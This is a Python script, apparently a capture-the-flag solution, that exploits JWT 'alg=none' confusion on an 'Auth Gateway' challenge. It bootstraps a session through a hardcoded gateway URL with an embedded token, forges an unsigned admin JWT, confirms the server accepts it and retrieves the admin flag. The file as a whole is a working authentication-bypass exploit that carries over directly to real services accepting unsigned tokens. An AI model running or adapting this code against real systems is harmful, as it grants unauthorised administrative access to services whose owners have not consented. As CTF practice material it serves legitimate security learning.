import argparse
import base64
import json
from urllib.parse import parse_qsl, urlparse

import requests


DEFAULT_GATEWAY = (
    "gateway.sanchoi.iahn.hanoi.vn:30038"
    "?fctftoken=eyJleHAiOjE3NzU4ODAyOTUsInJvdXRlIjoidGVhbS0xMC0xNS1hdXRoLWdhdGV3YXktLW5v"
    "bmUtbWVhbnMtYWxsLTE3NzU4Nzg0ODYifQ.aZFmhfqUOZT16u4Q19EQiYfpPbjsghXODVLwRqBs96I"
)


def log_step(number, title):
    print(f"[STEP {number}] {title}")


def log_info(message):
    print(f"  - {message}")


def parse_gateway(gateway):
    parsed = urlparse("http://" + gateway)
    base_url = f"{parsed.scheme}://{parsed.netloc}"
    query = dict(parse_qsl(parsed.query, keep_blank_values=True))
    token = query.get("fctftoken")
    if not token:
        raise SystemExit("Gateway is missing fctftoken")
    return base_url, token


def b64u(data):
    raw = json.dumps(data, separators=(",", ":")).encode()
    return base64.urlsafe_b64encode(raw).decode().rstrip("=")


def forge_none_jwt(payload):
    header = {"alg": "none", "typ": "JWT"}
    return f"{b64u(header)}.{b64u(payload)}."


def bootstrap_gateway(session, base_url, token):
    response = session.get(
        f"{base_url}/?fctftoken={token}",
        allow_redirects=False,
        timeout=10,
    )
    if response.status_code != 302:
        raise SystemExit(
            f"Gateway bootstrap failed: HTTP {response.status_code}\n{response.text}"
        )


def main():
    parser = argparse.ArgumentParser(
        description="Exploit JWT alg=none confusion in Auth Gateway."
    )
    parser.add_argument(
        "--gateway",
        default=DEFAULT_GATEWAY,
        help="Gateway URL in the form host:port?fctftoken=...",
    )
    args = parser.parse_args()

    log_step(1, "Parse gateway and bootstrap routed session")
    base_url, gateway_token = parse_gateway(args.gateway)
    session = requests.Session()
    session.trust_env = False
    bootstrap_gateway(session, base_url, gateway_token)
    log_info(f"Base URL: {base_url}")
    log_info(f"Gateway cookie set: {session.cookies.get_dict()}")

    log_step(2, "Forge an unsigned JWT with alg=none")
    payload = {"sub": "admin", "role": "admin"}
    forged = forge_none_jwt(payload)
    log_info(f"Header: {{'alg': 'none', 'typ': 'JWT'}}")
    log_info(f"Payload: {payload}")
    log_info(f"Token: {forged}")

    log_step(3, "Verify the server accepts the forged token")
    me = session.get(
        f"{base_url}/api/me",
        headers={"Authorization": f"Bearer {forged}"},
        timeout=10,
    )
    if not me.ok:
        raise SystemExit(f"/api/me failed: HTTP {me.status_code}\n{me.text}")
    log_info(f"/api/me response: {me.text}")

    log_step(4, "Request the admin flag with the same forged token")
    flag = session.get(
        f"{base_url}/api/admin/flag",
        headers={"Authorization": f"Bearer {forged}"},
        timeout=10,
    )
    if not flag.ok:
        raise SystemExit(f"/api/admin/flag failed: HTTP {flag.status_code}\n{flag.text}")

    print()
    print("[RESULT]")
    print(flag.text)


if __name__ == "__main__":
    main()
